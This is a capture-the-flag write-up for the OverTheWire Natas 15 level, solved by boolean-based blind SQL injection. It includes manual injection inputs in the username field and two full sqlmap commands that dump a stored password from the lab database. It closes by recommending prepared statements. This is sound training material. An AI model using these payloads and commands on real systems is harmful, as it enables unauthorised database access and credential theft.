# Natas 15 → Natas 16 — Finding a Password with SQLmap

## Objective

Find the password for `natas16` by testing the username field on Natas 15.

**Challenge URL:** `http://natas15.natas.labs.overthewire.org/`

## Observation

Natas 15 has a small form that checks whether a username exists. It does not show the password or any other database information.

The source code shows that the value entered in the username field is added directly to a database query:

```php
$query = "SELECT * from users where username=\"".$_REQUEST["username"]."\"";
```

The page gives one of two messages:

- `This user exists.`
- `This user doesn't exist.`

That small difference is enough to test whether a condition in the query is true or false. I first checked this manually with a true condition and then a false one. The page changed its response, confirming that the username field could be used for SQL injection.

## Approach

1. Open Natas 15 in **Burp Suite's built-in browser** and sign in with the credential from Natas 14.
2. Open **View sourcecode** and look at the query. Notice that the page checks only the username; there is no password field in this query.
3. I checked the difference manually in the username field with these two inputs:

   ```text
   natas16" AND '1'='1' #
   ```

   and then:

   ```text
   natas16" AND '1'='2' #
   ```

   The first condition is true and the second is false. The page's response changed accordingly, which confirmed that the input could affect the query.
4. I used **Kali Linux and SQLmap** to automate the testing instead of trying every possible password character by hand in Burp Intruder.
5. The first SQLmap run checked whether the `username` POST field was injectable. The command used was:

   ```bash
   sqlmap -u "http://natas15.natas.labs.overthewire.org/index.php" \
     --method=POST \
     --data="username=natas16" \
     --auth-type=Basic \
     --auth-cred="natas15:YOUR_NATAS15_PASSWORD" \
     --dbms=MySQL \
     -p username \
     --technique=B \
     --string="This user exists" \
     --level=5 \
     --risk=1 \
     --batch \
     -v 2
   ```

   Replace `YOUR_NATAS15_PASSWORD` with the Natas 15 password when running the command. The password is not included in this write-up.

6. SQLmap confirmed that the `username` field was vulnerable to **boolean-based blind SQL injection**. In simple terms, it could ask the page questions and use the two different messages to work out the answers.
7. I then ran SQLmap again, this time asking it to retrieve only the `natas16` row from the `users` table:

   ```bash
   sqlmap -u "http://natas15.natas.labs.overthewire.org/index.php" \
     --method=POST \
     --data="username=natas16" \
     --auth-type=Basic \
     --auth-cred="natas15:YOUR_NATAS15_PASSWORD" \
     --dbms=MySQL \
     -p username \
     --technique=B \
     --string="This user exists" \
     --level=5 \
     --risk=1 \
     -D natas15 \
     -T users \
     -C username,password \
     --where="username='natas16'" \
     --dump \
     --threads=1 \
     --batch
   ```

8. SQLmap retrieved the matching username and password. I used the password to sign in to Natas 16.

The password itself is intentionally left out of this write-up.

## A Few SQLmap Options, in Plain Words

| Option | What it does |
|---|---|
| `-u` | The full address of the Natas page being tested. |
| `--method=POST` | Sends the form as a POST request. |
| `--data="username=natas16"` | Sends the username field and its value. |
| `--auth-type=Basic` | Tells SQLmap that the page uses HTTP Basic Authentication. |
| `--auth-cred` | Supplies the Natas username and password for that login. |
| `-p username` | Tells SQLmap to test only the `username` field. |
| `--technique=B` | Uses the true-or-false style of testing. |
| `--string="This user exists"` | Tells SQLmap which message appears when its test is true. |
| `-D natas15` | Selects the database named `natas15`. This is the database name, not part of the website address. |
| `-T users` | Selects the `users` table. |
| `-C username,password` | Selects the two columns to retrieve. |
| `--where="username='natas16'"` | Limits the result to the row for `natas16`. |
| `--dump` | Retrieves and displays the selected data. |

## Why This Worked

The application added the username directly to its database query. By changing the input, it was possible to make the query check an extra condition.

The page did not show the password itself. It only showed whether the query found a matching row. SQLmap used that difference to ask many small questions and work out the stored password.

The first SQLmap command was used to confirm the problem. The second command used the database, table, column and username details to retrieve the particular row. That is why the two commands had different jobs.

## A Point That Can Trip Up Testers

The website address and the database name are two different things. The full Natas URL belongs after `-u`. The value after `-D` is the database name shown in the PHP source; here it is `natas15`. Do not add the database name to the website URL.

The full URL should include the correct host and `/index.php`. The page also requires Basic Authentication, so leaving out `--auth-type=Basic` or `--auth-cred` can stop SQLmap from reaching the form properly. Since the form sends `username` with POST, the command also needs `--method=POST` and `--data`.

I first tried saving a request from Burp, but Burp's **Save item** export was an XML file rather than the plain request format SQLmap expects for a request file. Using the full URL and POST data directly with `-u` was the simpler route.

When writing a multi-line command in Kali, keep each backslash (`\`) as the very last character on its line. Do not put a space after it, and do not add `>` before an option. Those characters can change how the terminal reads the command.

## Security Takeaway

A page can still be vulnerable even when it only displays a yes-or-no message. The application should use prepared statements so that the username is treated as ordinary text and cannot change the database query.

## References

- [OverTheWire — Natas](https://overthewire.org/wargames/natas/)
- [SQLmap — Usage](https://github.com/sqlmapproject/sqlmap/wiki/Usage)
- [OWASP — SQL Injection Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/SQL_Injection_Prevention_Cheat_Sheet.html)
